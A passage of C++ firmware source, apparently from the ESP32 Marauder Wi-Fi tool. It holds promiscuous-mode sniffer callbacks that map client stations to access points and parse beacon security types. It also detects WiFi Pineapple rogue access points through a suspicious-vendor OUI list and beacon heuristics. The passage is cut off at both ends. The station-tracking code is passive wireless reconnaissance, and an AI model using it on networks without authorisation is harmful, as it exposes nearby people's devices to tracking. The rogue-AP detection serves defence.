              Serial.print(F(" "));
          }

          ap.rssi = snifferPacket->rx_ctrl.rssi;

          ap.sec = security_type;

          ap.wps = wps;

          ap.packets = 0;

          ap.man = "";
          ap.last_seen_ms = millis();

          if (!marauder::memoryGuardedAdd(access_points, ap))
            delete ap.stations;
        }

        Serial.println();

        buffer_obj.append(snifferPacket, len);

        return;
      }
    }
  }

  // We got a client possibly associated with AP. Check for AP association
  //if ((snifferPacket->payload[0] != 0x80) && (wifi_scan_obj.currentScanMode == WIFI_SCAN_AP_STA)) {
  if ((type == WIFI_PKT_DATA) && (wifi_scan_obj.currentScanMode == WIFI_SCAN_AP_STA)) {
    #ifdef HAS_SCREEN
      display_string = CYAN_KEY;
    #endif
    // Setup our ap and destination addrs
    char ap_addr[] = "00:00:00:00:00:00";
    char dst_addr[] = "00:00:00:00:00:00";

    int ap_index = 0;

    // Check if frame has ap in list of APs and determine position
    uint8_t frame_offset = 0;
    int offsets[2] = {10, 4};
    bool matched_ap = false;
    bool ap_is_src = false;

    bool mac_match = true;

    // Check both addrs for AP addr
    for (int y = 0; y < 2; y++) {
      // Iterate through all APs
      for (int i = 0; i < access_points->size(); i++) {
        mac_match = true;
        
        // Go through each byte in addr
        for (int x = 0; x < 6; x++) {
          if (snifferPacket->payload[x + offsets[y]] != access_points->get(i).bssid[x]) {
            mac_match = false;
            break;
          }
        }
        if (mac_match) {
          matched_ap = true;
          if (offsets[y] == 10)
            ap_is_src = true;
          ap_index = i;
          getMAC(ap_addr, snifferPacket->payload, offsets[y]);
          break;
        }
      }
      if (matched_ap)
        break;
    }

    // If did not find ap from list in frame, drop frame
    if (!matched_ap)
      return;
    else {
      if (ap_is_src)
        frame_offset = 4;
      else
        frame_offset = 10;
    }    

    // Check if we already have this station
    bool in_list = false;
    for (int i = 0; i < stations->size(); i++) {
      mac_match = true;
      
      for (int x = 0; x < 6; x++) {
        if (snifferPacket->payload[x + frame_offset] != stations->get(i).mac[x]) {
          mac_match = false;
          break;
        }
      }
      if (mac_match) {
        in_list = true;
        Station station = stations->get(i);
        station.last_seen_ms = millis();
        stations->set(i, station);
        break;
      }
    }

    getMAC(dst_addr, snifferPacket->payload, 4);

    // Check if dest is broadcast
    if (in_list) {
      recon_obj.queueRepeat('S', &snifferPacket->payload[frame_offset],
                            snifferPacket->rx_ctrl.rssi,
                            snifferPacket->rx_ctrl.channel);
    }
    if ((in_list) || (strcmp(dst_addr, "ff:ff:ff:ff:ff:ff") == 0))
      return;
    
    // Add to list of stations
    bool station_retained = false;
    if (mem_check) {
      // GCOVR_EXCL_START -- requires a live promiscuous WiFi packet callback.
      Station sta = {};
      for (int mac_byte = 0; mac_byte < 6; mac_byte++)
        sta.mac[mac_byte] = snifferPacket->payload[frame_offset + mac_byte];
      sta.selected = false;
      sta.packets = 0;
      sta.ap = static_cast<uint16_t>(ap_index);
      sta.last_seen_ms = millis();
      // GCOVR_EXCL_STOP

      station_retained = marauder::memoryGuardedAdd(stations, sta);
    }

    // Print findings to serial
    Serial.print((String)stations->size() + ": ");
    
    char sta_addr[] = "00:00:00:00:00:00";
    
    if (ap_is_src) {
      Serial.print(F("ap: "));
      Serial.print(ap_addr);
      Serial.print(F(" -> sta: "));
      getMAC(sta_addr, snifferPacket->payload, 4);
      Serial.println(sta_addr);
    }
    else {
      Serial.print(F("sta: "));
      getMAC(sta_addr, snifferPacket->payload, 10);
      Serial.print(sta_addr);
      Serial.print(F(" -> ap: "));
      Serial.println(ap_addr);
    }

    //display_string.concat(replaceOUIWithManufacturer(sta_addr));
    display_string.concat(screenMac(sta_addr));

    display_string.concat(" -> ");
    display_string.concat(screenName(access_points->get(ap_index).essid));

    int temp_len = display_string.length();

    #ifdef HAS_SCREEN
      for (int i = 0; i < 50 - temp_len; i++)
      {
        display_string.concat(" ");
      }

      Serial.print(F(" "));

      if (!recon_obj.suppressScanUi())
        display_obj.queueLine(display_string);
    #endif

    if (station_retained) {
      AccessPoint ap = access_points->get(ap_index);
      marauder::memoryGuardedAdd(ap.stations, stations->size() - 1);

      access_points->set(ap_index, ap);
    }

    buffer_obj.append(snifferPacket, len);
  }
}

/*bool WiFiScan::beaconHasWPS(const uint8_t* payload, int len) {
  int i = 36; // skip radiotap + fixed 802.11 header

  while (i < len - 2) {
    uint8_t tagNumber = payload[i];
    uint8_t tagLength = payload[i + 1];

    if (i + 2 + tagLength > len) break; // prevent overflow
    const uint8_t* tagData = &payload[i + 2];

    // Look for Tag Number 0xDD (Vendor Specific)
    if (tagNumber == 0xDD && tagLength >= 6) {
      // Check for WPS OUI: 00:50:F2 and WPS type: 0x04
      if (tagData[0] == 0x00 && tagData[1] == 0x50 && tagData[2] == 0xF2 && tagData[3] == 0x04) {
        // Parse the WPS IE data starting after the OUI and type
        int wpsLen = tagLength - 4;
        const uint8_t* wpsData = &tagData[4];
        int j = 0;

        while (j + 4 <= wpsLen) {
          uint16_t attrType = (wpsData[j] << 8) | wpsData[j + 1];
          uint16_t attrLen  = (wpsData[j + 2] << 8) | wpsData[j + 3];

          if (j + 4 + attrLen > wpsLen) break; // prevent overflow

          if (attrType == 0x1008 && attrLen == 2) { // Config Methods attribute
            uint16_t configMethods = (wpsData[j + 4] << 8) | wpsData[j + 5];

            // Check for any vulnerable method
            if (configMethods & (WPS_CONFIG_LABEL |
                                 WPS_CONFIG_DISPLAY |
                                 WPS_CONFIG_KEYPAD |
                                 WPS_CONFIG_VIRT_DISPLAY |
                                 WPS_CONFIG_PHY_DISPLAY |
                                 WPS_CONFIG_PUSH_BUTTON |
                                 WPS_CONFIG_VIRT_PUSH_BUTTON |
                                 WPS_CONFIG_PHY_PUSH_BUTTON)) {
              return true;
            }
          }

          j += 4 + attrLen;
        }
      }
    }

    i += 2 + tagLength;
  }

  return false;
}*/

uint8_t WiFiScan::getSecurityType(const uint8_t* beacon, uint16_t len) {
  if (len < 36) return WIFI_SECURITY_OPEN;

    const uint8_t* frame = beacon;
    const uint8_t* ies = beacon + 36; // Tagged parameters start after fixed 802.11 header
    uint16_t ies_len = len - 36;

    bool hasRSN = false;
    bool hasWPA = false;
    bool isEnterprise = false;
    bool isWPA3 = false;
    bool isWAPI = false;

    uint16_t i = 0;
    while (i + 2 <= ies_len) {
        uint8_t tag_id  = ies[i];
        uint8_t tag_len = ies[i + 1];

        if (i + 2 + tag_len > ies_len) break; // Malformed IE, stop parsing

        const uint8_t* tag_data = ies + i + 2;

        // ── RSN IE (Tag 48) — indicates WPA2/WPA3 ────────────────────
        if (tag_id == 48) {
            hasRSN = true;

            // Minimum size to reach AKM list:
            // version(2) + group cipher(4) + pairwise count(2) + 1 suite(4) + AKM count(2) = 14
            if (tag_len < 14) { i += 2 + tag_len; continue; }

            // Skip version (2 bytes) and group cipher suite (4 bytes)
            uint16_t offset = 6;

            // Read pairwise cipher suite count and skip over the entire pairwise list
            // This offset is dynamic — hardcoding byte 14 is wrong when count > 1
            uint16_t pw_count = tag_data[offset] | ((uint16_t)tag_data[offset + 1] << 8);
            offset += 2 + pw_count * 4;

            // Bounds check before reading AKM count
            if (offset + 2 > tag_len) { i += 2 + tag_len; continue; }

            uint16_t akm_count = tag_data[offset] | ((uint16_t)tag_data[offset + 1] << 8);
            offset += 2;

            // Iterate over each AKM suite (4 bytes: 3-byte OUI + 1-byte type)
            for (uint16_t a = 0; a < akm_count; a++) {
                if (offset + 4 > tag_len) break;

                // OUI 00:0F:AC identifies IEEE 802.11 standard AKM suites
                bool isIEEE = (tag_data[offset]     == 0x00 &&
                               tag_data[offset + 1] == 0x0f &&
                               tag_data[offset + 2] == 0xac);

                uint8_t akmType = tag_data[offset + 3];

                if (isIEEE) {
                    if (akmType == 1 ||
                        akmType == 3 ||
                        akmType == 12 ||
                        akmType == 13)
                    isEnterprise = true; // 802.1X authentication (WPA2-Enterprise) | FT over 802.1X | FILS-SHA256 (WPA3-Enterprise) | FILS-SHA384 (WPA3-Enterprise)
                    if (akmType == 8)  isWPA3 = true;       // SAE (Simultaneous Authentication of Equals) — WPA3-Personal
                }

                offset += 4;
            }
        }

        // ── WPA IE (Tag 221, OUI 00:50:F2:01) — indicates WPA1 ───────
        else if (tag_id == 221 && tag_len >= 8 &&
                 tag_data[0] == 0x00 && tag_data[1] == 0x50 &&
                 tag_data[2] == 0xf2 && tag_data[3] == 0x01) {
            hasWPA = true;

            if (tag_len < 14) { i += 2 + tag_len; continue; }

            // WPA IE layout: OUI(3) + type(1) + version(2) + group cipher(4) = 10 bytes before pairwise count
            uint16_t offset = 10;
            uint16_t pw_count = tag_data[offset] | ((uint16_t)tag_data[offset + 1] << 8);
            offset += 2 + pw_count * 4;

            if (offset + 2 > tag_len) { i += 2 + tag_len; continue; }

            uint16_t akm_count = tag_data[offset] | ((uint16_t)tag_data[offset + 1] << 8);
            offset += 2;

            // Check each AKM suite for 802.1X (WPA-Enterprise)
            for (uint16_t a = 0; a < akm_count; a++) {
                if (offset + 4 > tag_len) break;

                // OUI 00:50:F2 is Microsoft's OUI used in WPA IE
                bool isMSOUI = (tag_data[offset]     == 0x00 &&
                                tag_data[offset + 1] == 0x50 &&
                                tag_data[offset + 2] == 0xf2);

                if (isMSOUI && tag_data[offset + 3] == 0x01) isEnterprise = true; // AKM type 1 = 802.1X

                offset += 4;
            }
        }

        // ── WAPI IE (Tag 68) — Chinese national Wi-Fi security standard ──
        else if (tag_id == 68) {
            isWAPI = true;
        }

        i += 2 + tag_len;
    }

    // ── Security type decision tree (most specific first) ────────────
    if (isWAPI)                 return WIFI_SECURITY_WAPI;
    if (isWPA3 && isEnterprise) return WIFI_SECURITY_WPA3_ENTERPRISE;
    if (isWPA3)                 return WIFI_SECURITY_WPA3;
    if (hasRSN && isEnterprise) return WIFI_SECURITY_WPA2_ENTERPRISE;
    if (hasRSN && hasWPA)       return WIFI_SECURITY_WPA_WPA2_MIXED;
    if (hasRSN)                 return WIFI_SECURITY_WPA2;
    if (hasWPA)                 return isEnterprise ? WIFI_SECURITY_WPA2_ENTERPRISE
                                                    : WIFI_SECURITY_WPA;

    // WEP is not advertised via IEs — detected through the Privacy bit (bit 4)
    // in the Capability Information field at bytes 34-35 (little-endian)
    uint16_t capab = (uint16_t)frame[34] | ((uint16_t)frame[35] << 8);
    if (capab & 0x0010) return WIFI_SECURITY_WEP;

    return WIFI_SECURITY_OPEN;
}

void WiFiScan::processPwnagotchiBeacon(const uint8_t* frame, int length) {
  int jsonStartIndex = 36;
  int jsonEndIndex = length;

  while (jsonStartIndex < length && frame[jsonStartIndex] != '{') jsonStartIndex++;
  while (jsonEndIndex > jsonStartIndex && frame[jsonEndIndex - 1] != '}') jsonEndIndex--;

  if (jsonStartIndex >= jsonEndIndex)
    return;

  String jsonString = String((char*)frame + jsonStartIndex, jsonEndIndex - jsonStartIndex);

  size_t jsonCapacity = jsonString.length() * 1.5;

  if (jsonCapacity > ESP.getFreeHeap())
    return;

  StaticJsonDocument<2048> doc;
  DeserializationError error = deserializeJson(doc, jsonString);

  if (error)
    return;

  if (doc.containsKey("name") && doc.containsKey("pwnd_tot")) {
    const char* name = doc["name"];
    const char* ver = doc["version"];
    int pwnd_tot = doc["pwnd_tot"];
    bool deauth = doc["policy"]["deauth"];
    int uptime = doc["uptime"];

    Serial.print(F("Name: "));
    Serial.println(name);
    Serial.print(F("Pwnd #: "));
    Serial.println(pwnd_tot);

    #ifdef HAS_SCREEN

      display_obj.queueLine(String("Name: ") + screenIdentifier(name) + ",                 ");
      display_obj.queueLine("      Pwnd: " + String(pwnd_tot) + ",             ");
      display_obj.queueLine("    Uptime: " + String(uptime) + ",               ");
      if (deauth)
        display_obj.queueLine("    Deauth: true,                       ");
      else
        display_obj.queueLine("    Deauth: false,                      ");

      display_obj.queueLine(String("       Ver: ") + ver + "                   ");
    #endif
  } 
}

// PINEAPPLE LOGIC

// Define lookup table for Pineapple OUIs

const WiFiScan::SuspiciousVendor WiFiScan::suspicious_vendors[] = {
    // Alfa
    {"Alfa Inc", SUSPICIOUS_WHEN_OPEN, {0x00C0CA}, 1},
    
    // Orient Power (Pineapple MK7)
    {"Orient Power Home Network Ltd", SUSPICIOUS_ALWAYS, {0x001337}, 1},
    
    // Shenzhen Century
    {"Shenzhen Century Xinyang Technology Co Ltd", SUSPICIOUS_WHEN_OPEN, {0x1CBFCE}, 1},
    
    // IEEE
    {"IEEE Registration Authority", SUSPICIOUS_WHEN_OPEN, {0x0CEFAF}, 1},
    
    // Hak5 (Locally Administered)
    {"Hak5", SUSPICIOUS_WHEN_PROTECTED, {0x02C0CA, 0x021337}, 2},
    
    // MediaTek
    {"MediaTek Inc", SUSPICIOUS_ALWAYS, {0x000A00, 0x000C43, 0x000CE7, 0x0017A5}, 4},
    
    // Panda Wireless
    {"Panda Wireless Inc", SUSPICIOUS_ALWAYS, {0x9CEFD5, 0x9CE5D5}, 2},
    
    // Unassigned/Spoofed
    {"Unassigned/Spoofed", SUSPICIOUS_ALWAYS, {0xDEADBE}, 1}
};

// Total OUI count: 13

// Update the number of vendors constant
const int WiFiScan::NUM_SUSPICIOUS_VENDORS = sizeof(WiFiScan::suspicious_vendors) / sizeof(WiFiScan::suspicious_vendors[0]);

// This fixes picking up a AP on an adjacent channel.
int WiFiScan::extractPineScanChannel(const uint8_t* payload, int len) {
    if (len < 38) return -1; // Ensure we have enough data

    // Jump to the element fields after the fixed beacon header and SSID field
    int pos = 36 + payload[37] + 2; // 36 fixed header bytes + SSID length + 2 bytes for SSID tag info

    // Search through the tags for the channel information (DS Parameter Set, tag number 3)
    while (pos < len - 2) {
        uint8_t tag_num = payload[pos];
        uint8_t tag_len = payload[pos + 1];
        
        // Safety check to prevent buffer overruns
        if (pos + 2 + tag_len > len) break;
        
        // Found DS Parameter Set (tag 3), channel is the next byte
        if (tag_num == 3 && tag_len == 1) {
            return payload[pos + 2]; // Return the channel
        }
        pos += tag_len + 2;
    }
    
    // If channel not found in the beacon, return the one from rx_ctrl
    return -1;
}

// Function to count tagged parameters in beacon frames
bool countPineScanTaggedParameters(const uint8_t* payload, int len) {
  int ssid_len = payload[37];
  int pos = 36 + ssid_len + 2;
  
  // Check if next tag is the DS Parameter (channel info) - tag number 3
  if (pos < len - 2 && payload[pos] == 3 && payload[pos+1] == 1) {
    // Check for end of packet after DS Parameter (no more tags)
    int next_pos = pos + 2 + payload[pos+1];
    return (next_pos >= len || next_pos + 2 > len);
  }
  
  return false;
}

void WiFiScan::pineScanSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  extern WiFiScan wifi_scan_obj;

  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;

  String display_string = "";
  String essid = "";

  if (type == WIFI_PKT_MGMT) {
    len -= 4;
    const wifi_ieee80211_packet_t *ipkt = (wifi_ieee80211_packet_t *)snifferPacket->payload;
    const WifiMgmtHdr *hdr = &ipkt->hdr;
  
    #ifdef HAS_SCREEN
      int buff = display_obj.display_buffer->size();
    #else
      int buff = 0;
    #endif
    
    if ((snifferPacket->payload[0] == 0x80) && (buff == 0)) {
      buffer_obj.append(snifferPacket, len); // Capture all beacons
      
      // Extract MAC address for Pineapple detection
      uint8_t mac_addr[6];
      for (int i = 0; i < 6; i++) {
        mac_addr[i] = snifferPacket->payload[10 + i];
      }

      // Extract channel from the beacon frame
      int ap_channel = WiFiScan::extractPineScanChannel(snifferPacket->payload, len);
      if (ap_channel == -1) {
        ap_channel = snifferPacket->rx_ctrl.channel;
      }
      
      // Extract capability flags
      uint16_t capab_info = ((uint16_t)snifferPacket->payload[34] | ((uint16_t)snifferPacket->payload[35] << 8));
      bool suspicious_capability = (capab_info == 0x0001);
      bool tag_count = countPineScanTaggedParameters(snifferPacket->payload, len);
      bool tag_and_susp_cap = suspicious_capability && tag_count;

      bool is_protected = (capab_info & 0x10) != 0;
      bool is_open = !is_protected;
      String auth_type = is_open ? "OPEN" : "PROTECTED";

      // Check for suspicious OUIs
      uint8_t oui[3] = {snifferPacket->payload[10], snifferPacket->payload[11], snifferPacket->payload[12]};
      uint32_t oui_value = ((uint32_t)oui[0] << 16) | ((uint32_t)oui[1] << 8) | oui[2];
      
      bool suspicious_oui = false;
      bool pinescan_match = false;
      bool pinescan_match_by_oui = false;
      const char* vendor_name = "Unknown";

      // Check against suspicious vendors list
      for (int i = 0; i < WiFiScan::NUM_SUSPICIOUS_VENDORS; i++) {
        const WiFiScan::SuspiciousVendor& vendor = WiFiScan::suspicious_vendors[i];

        // Check each OUI for this vendor
        for (int j = 0; j < vendor.oui_count; j++) {
          if (oui_value == vendor.ouis[j]) {
            if ((vendor.security_flags & SUSPICIOUS_ALWAYS) || 
                (is_open && (vendor.security_flags & SUSPICIOUS_WHEN_OPEN)) || 
                (is_protected && (vendor.security_flags & SUSPICIOUS_WHEN_PROTECTED))) {
              suspicious_oui = true;
              pinescan_match = true;
              vendor_name = vendor.vendor_name;
              pinescan_match_by_oui = true;
              break;
            }
          }
        }
        if (pinescan_match_by_oui) break;
      }

      pinescan_match = pinescan_match || tag_and_susp_cap;
      
      if ((tag_and_susp_cap) && !suspicious_oui) {
        vendor_name = "Unknown";
      }

      // Check if we have already seen this MAC
      int ap_index = -1;
      bool already_tracked = false;
      
      // Find if have seen this MAC before in the tracking list
      for (int i = 0; i < wifi_scan_obj.pinescan_trackers->size(); i++) {
        bool mac_match = true;
        for (int x = 0; x < 6; x++) {
          if (mac_addr[x] != wifi_scan_obj.pinescan_trackers->get(i).mac[x]) {
            mac_match = false;
            break;
          }
        }
        
        if (mac_match) {
          ap_index = i;
          already_tracked = true;
          break;
        }
      }

      // Check if already in confirmed list
      bool already_confirmed = false;
      int confirmed_index = -1;
      
      for (int i = 0; i < wifi_scan_obj.confirmed_pinescan->size(); i++) {
        bool mac_match = true;
        for (int x = 0; x < 6; x++) {
          if (mac_addr[x] != wifi_scan_obj.confirmed_pinescan->get(i).mac[x]) {
            mac_match = false;
            break;
          }
        }
        if (mac_match) {
          already_confirmed = true;
          confirmed_index = i;
          break;
        }
      }

      // If already confirmed, just update it and return
      if (already_confirmed) {
        if (snifferPacket->payload[37] <= 0) {
          essid = "[hidden]";
        } else {
          for (int i = 0; i < snifferPacket->payload[37]; i++) {
            essid.concat((char)snifferPacket->payload[i + 38]);
          }
        }

        ConfirmedPineScan confirmed = wifi_scan_obj.confirmed_pinescan->get(confirmed_index);
        if (snifferPacket->rx_ctrl.rssi > confirmed.rssi) {
          confirmed.rssi = snifferPacket->rx_ctrl.rssi;
        }
        if (essid != "" && essid != "[hidden]") {
          confirmed.essid = essid;
        }
        wifi_scan_obj.confirmed_pinescan->set(confirmed_index, confirmed);
        return;
      }
      
      // Add to tracking list if new
      if (!already_tracked) {
        // Check if we've reached the maximum number of tracked APs
        if (wifi_scan_obj.pinescan_trackers->size() >= MAX_AP_ENTRIES) {
          if (!wifi_scan_obj.pinescan_list_full_reported) {
            Serial.println(F("AP List Full - Clearing list to make room"));
            wifi_scan_obj.pinescan_list_full_reported = true;
            wifi_scan_obj.pinescan_trackers->clear();
          }
          
          // Add the current AP to the freshly cleared list
          PineScanTracker new_tracker;
          memcpy(new_tracker.mac, mac_addr, 6);
          new_tracker.suspicious_oui = suspicious_oui;
          new_tracker.tag_and_susp_cap = tag_and_susp_cap;
          new_tracker.channel = ap_channel;
          new_tracker.rssi = snifferPacket->rx_ctrl.rssi;
          new_tracker.reported = false;
          if (!marauder::memoryGuardedAdd(
                  wifi_scan_obj.pinescan_trackers, new_tracker)) return;
          ap_index = wifi_scan_obj.pinescan_trackers->size() - 1;
          
          // Reset the full reported flag since we've made room
          wifi_scan_obj.pinescan_list_full_reported = false;
        } else {
          // Add to tracking list when there is room
          PineScanTracker new_tracker;
          memcpy(new_tracker.mac, mac_addr, 6);
          new_tracker.suspicious_oui = suspicious_oui;
          new_tracker.tag_and_susp_cap = tag_and_susp_cap;
          new_tracker.channel = ap_channel;
          new_tracker.rssi = snifferPacket->rx_ctrl.rssi;
          new_tracker.reported = false;
          if (!marauder::memoryGuardedAdd(
                  wifi_scan_obj.pinescan_trackers, new_tracker)) return;
          ap_index = wifi_scan_obj.pinescan_trackers->size() - 1;
        }
      } else {
        // Update existing tracker
        PineScanTracker tracker = wifi_scan_obj.pinescan_trackers->get(ap_index);
				
        if (snifferPacket->rx_ctrl.rssi > tracker.rssi) {
          tracker.rssi = snifferPacket->rx_ctrl.rssi;
        }
        
        if (!tracker.suspicious_oui && suspicious_oui) {
          tracker.suspicious_oui = true;
        }
        
        if (!tracker.tag_and_susp_cap && tag_and_susp_cap) {
          tracker.tag_and_susp_cap = true;
        }
        
        wifi_scan_obj.pinescan_trackers->set(ap_index, tracker);
      }

      // If we have a match and it is not already in the confirmed list, add it
      if (pinescan_match) {
        if (wifi_scan_obj.confirmed_pinescan->size() >= MAX_PINESCAN_ENTRIES) {
          if (!wifi_scan_obj.pinescan_list_full_reported) {
            Serial.println(F("Confirmed PineScan List Full - Cannot add more"));
            wifi_scan_obj.pinescan_list_full_reported = true;
          }
          return; // Stop processing completely if list is full
        }
        
        if (snifferPacket->payload[37] <= 0) {
          essid = "[hidden]";
        } else {
          for (int i = 0; i < snifferPacket->payload[37]; i++) {
            essid.concat((char)snifferPacket->payload[i + 38]);
          }
        }

        String detection = "";
        if (pinescan_match_by_oui) {
          detection = "SUSP_OUI";
        } else if (tag_and_susp_cap) {
          detection = "TAG+SUSP_CAP";
        } else {
          detection = "OTHER";
        }

        char addr[] = "00:00:00:00:00:00";
        getMAC(addr, mac_addr, 0);

        // Add to confirmed Pineapple list
        ConfirmedPineScan new_confirmed;
        memcpy(new_confirmed.mac, mac_addr, 6);
        new_confirmed.detection_type = detection;
        new_confirmed.essid = essid;
        new_confirmed.channel = ap_channel;
        new_confirmed.rssi = snifferPacket->rx_ctrl.rssi;
        new_confirmed.displayed = false;
        if (!marauder::memoryGuardedAdd(
                wifi_scan_obj.confirmed_pinescan, new_confirmed)) return;

        // Mark as reported in the tracker
        if (already_tracked) {
          PineScanTracker tracker = wifi_scan_obj.pinescan_trackers->get(ap_index);
          tracker.reported = true;
          wifi_scan_obj.pinescan_trackers->set(ap_index, tracker);
        }

        // Only display MAX_DISPLAY_ENTRIES entries per MAC
        int displayed_count = 0;
        for (int i = 0; i < wifi_scan_obj.confirmed_pinescan->size(); i++) {
          bool mac_match = true;
          for (int x = 0; x < 6; x++) {
            if (mac_addr[x] != wifi_scan_obj.confirmed_pinescan->get(i).mac[x]) {
              mac_match = false;
              break;
            }
          }
          
          if (mac_match && wifi_scan_obj.confirmed_pinescan->get(i).displayed) {
            displayed_count++;
          }
        }

        // Only display if we have not hit the display limit for this MAC
        if (displayed_count < MAX_DISPLAY_ENTRIES) {
          int idx = wifi_scan_obj.confirmed_pinescan->size() - 1;
          ConfirmedPineScan to_display = wifi_scan_obj.confirmed_pinescan->get(idx);
          to_display.displayed = true;
          wifi_scan_obj.confirmed_pinescan->set(idx, to_display);
          
          // Create display string
          String log_line = "MAC: " + String(addr) + 
                        " CH: " + String(ap_channel) +
                        " RSSI: " + String(snifferPacket->rx_ctrl.rssi) + 
                        " DET: " + detection +
                        " SSID: " + essid;
          log_line += "\n";
          delay(random(0, 10));
          Serial.print(log_line);

          #ifdef HAS_FULL_SCREEN

            display_string.concat("MAC: " + screenMac(String(addr)));
            display_string.concat(" CH: " + String(ap_channel));
            display_string.concat(" RSSI: " + String(snifferPacket->rx_ctrl.rssi));

            int temp_len = display_string.length();
            for (int i = 0; i < 40 - temp_len; i++) {
              display_string.concat(" ");
            }
            
            display_obj.queueLine(display_string);

            display_string = "";
            display_string.concat("DET: " + detection);
            display_string.concat(" SSID: " + screenName(essid));

            temp_len = display_string.length();
            for (int i = 0; i < 40 - temp_len; i++) {
              display_string.concat(" ");
            }

            display_obj.queueLine(display_string);

            display_string = "";
            for (int i = 0; i < 60; i++) {
              display_string.concat("-");
            }

            display_obj.queueLine(display_string);
            
          #elif defined(HAS_MINI_SCREEN)
            // Add MAC and channel
            display_string.concat("MAC: " + screenMac(String(addr)));
            display_string.concat(" CH: " + String(ap_channel));

            int temp_len = display_string.length();
            for (int i = 0; i < 40 - temp_len; i++) {
              display_string.concat(" ");
            }
            
            display_obj.queueLine(display_string);

            // Add RSSI and Detection method
            display_string = "";
            display_string.concat("RSSI: " + String(snifferPacket->rx_ctrl.rssi));
            display_string.concat(" DET: " + detection);

            temp_len = display_string.length();
            for (int i = 0; i < 40 - temp_len; i++) {
              display_string.concat(" ");
            }

            display_obj.queueLine(display_string);

            // Add SSID
            display_string = "";
            display_string.concat("SSID: " + screenName(essid));

            temp_len = display_string.length();
            for (int i = 0; i < 40 - temp_len; i++) {
              display_string.concat(" ");
            }

            display_obj.queueLine(display_string);

            // Add delin
            display_string = "";
            for (int i = 0; i < 60; i++) {
              display_string.concat("-");
            }

            display_obj.queueLine(display_string);
          #endif
        }
      }
    }
  }
}

void WiFiScan::multiSSIDSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  extern WiFiScan wifi_scan_obj;

  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;

  String display_string = "";
  String essid = "";

  if (type == WIFI_PKT_MGMT) {
    len -= 4;
    const wifi_ieee80211_packet_t *ipkt = (wifi_ieee80211_packet_t *)snifferPacket->payload;
    const WifiMgmtHdr *hdr = &ipkt->hdr;
  
    #ifdef HAS_SCREEN
      int buff = display_obj.display_buffer->size();
    #else
      int buff = 0;
    #endif
    
    if ((snifferPacket->payload[0] == 0x80) && (buff == 0)) {
      buffer_obj.append(snifferPacket, len); // Capture all beacons
      
      // Extract MAC address
      uint8_t mac_addr[6];
      for (int i = 0; i < 6; i++) {
        mac_addr[i] = snifferPacket->payload[10 + i];
      }

      // Extract channel from the beacon frame
      int ap_channel = WiFiScan::extractPineScanChannel(snifferPacket->payload, len);
      if (ap_channel == -1) {
        ap_channel = snifferPacket->rx_ctrl.channel;
      }
      
      // Process SSID and compute hash
      uint16_t ssid_hash = 0;
      if (snifferPacket->payload[37] > 0) {
        // Compute Whole SSID hash directly from payload
        for (int i = 0; i < (int)snifferPacket->payload[37]; i++) {
          char c = snifferPacket->payload[i + 38];
          ssid_hash = ((ssid_hash << 5) + ssid_hash) + c;
        }
      } else {
        ssid_hash = 0xFFFF; // hash for hidden SSIDs
      }
      
      // Check for multiple unique SSIDs from same MAC
      bool multi_ssid_ap = false;
      int ap_index = -1;
      
      // Find if have seen this MAC before
      for (int i = 0; i < wifi_scan_obj.multissid_trackers->size(); i++) {
        bool mac_match = true;
        for (int x = 0; x < 6; x++) {
          if (mac_addr[x] != wifi_scan_obj.multissid_trackers->get(i).mac[x]) {
            mac_match = false;
            break;
          }
        }
        
        if (mac_match) {
          ap_index = i;
          break;
        }
      }

      bool already_confirmed = false;
      int confirmed_index = -1;
      for (int i = 0; i < wifi_scan_obj.confirmed_multissid->size(); i++) {
        bool mac_match = true;
        for (int x = 0; x < 6; x++) {
          if (mac_addr[x] != wifi_scan_obj.confirmed_multissid->get(i).mac[x]) {
            mac_match = false;
            break;
          }
        }
        if (mac_match) {
          already_confirmed = true;
          confirmed_index = i;
          break;
        }
      }

      // If already confirmed, just update and return
      if (already_confirmed) {
        if (snifferPacket->payload[37] <= 0) {
          essid = "[hidden]";
        } else {
          for (int i = 0; i < snifferPacket->payload[37]; i++) {
            essid.concat((char)snifferPacket->payload[i + 38]);
          }
        }

        ConfirmedMultiSSID confirmed = wifi_scan_obj.confirmed_multissid->get(confirmed_index);
        if (snifferPacket->rx_ctrl.rssi > confirmed.rssi) {
          confirmed.rssi = snifferPacket->rx_ctrl.rssi;
        }
        if (essid != "" && essid != "[hidden]") {
          confirmed.essid = essid;
        }
        wifi_scan_obj.confirmed_multissid->set(confirmed_index, confirmed);
        return;
      }
      
      if (ap_index == -1) {
        if (wifi_scan_obj.confirmed_multissid->size() >= MAX_MULTISSID_ENTRIES) {
          if (!wifi_scan_obj.multissid_list_full_reported) {
            Serial.println(F("Confirmed MultiSSID List Full - Cannot add more"));
            wifi_scan_obj.multissid_list_full_reported = true;
          }
          return; // Stop processing completely if list is full
        }
          
        // Check if we have reached the maximum number of tracked APs
        if (wifi_scan_obj.multissid_trackers->size() >= MAX_AP_ENTRIES) {
          if (!wifi_scan_obj.multissid_list_full_reported) {
            Serial.println(F("AP List Full - Clearing list to make room"));
            wifi_scan_obj.multissid_list_full_reported = true;
            wifi_scan_obj.multissid_trackers->clear();
          }
          
          // Add the current AP to the freshly cleared list
          MultiSSIDTracker new_tracker;
          memcpy(new_tracker.mac, mac_addr, 6);
          new_tracker.ssid_hashes[0] = ssid_hash;
          new_tracker.unique_ssid_count = 1;
          new_tracker.reported = false;
          if (!marauder::memoryGuardedAdd(
                  wifi_scan_obj.multissid_trackers, new_tracker)) return;
          ap_index = wifi_scan_obj.multissid_trackers->size() - 1;
          
          // Reset the full reported flag since we've made room
          wifi_scan_obj.multissid_list_full_reported = false;
        } else {
          // Add to tracking list when there is room
          MultiSSIDTracker new_tracker;
          memcpy(new_tracker.mac, mac_addr, 6);
          new_tracker.ssid_hashes[0] = ssid_hash;
          new_tracker.unique_ssid_count = 1;
          new_tracker.reported = false;
          if (!marauder::memoryGuardedAdd(
                  wifi_scan_obj.multissid_trackers, new_tracker)) return;
          ap_index = wifi_scan_obj.multissid_trackers->size() - 1;
        }
      } else {
        MultiSSIDTracker tracker = wifi_scan_obj.multissid_trackers->get(ap_index);
        
        // Check if we have already seen this SSID hash
        bool hash_found = false;
        for (int i = 0; i < min(MULTISSID_THRESHOLD, (int)tracker.unique_ssid_count); i++) {
          if (tracker.ssid_hashes[i] == ssid_hash) {
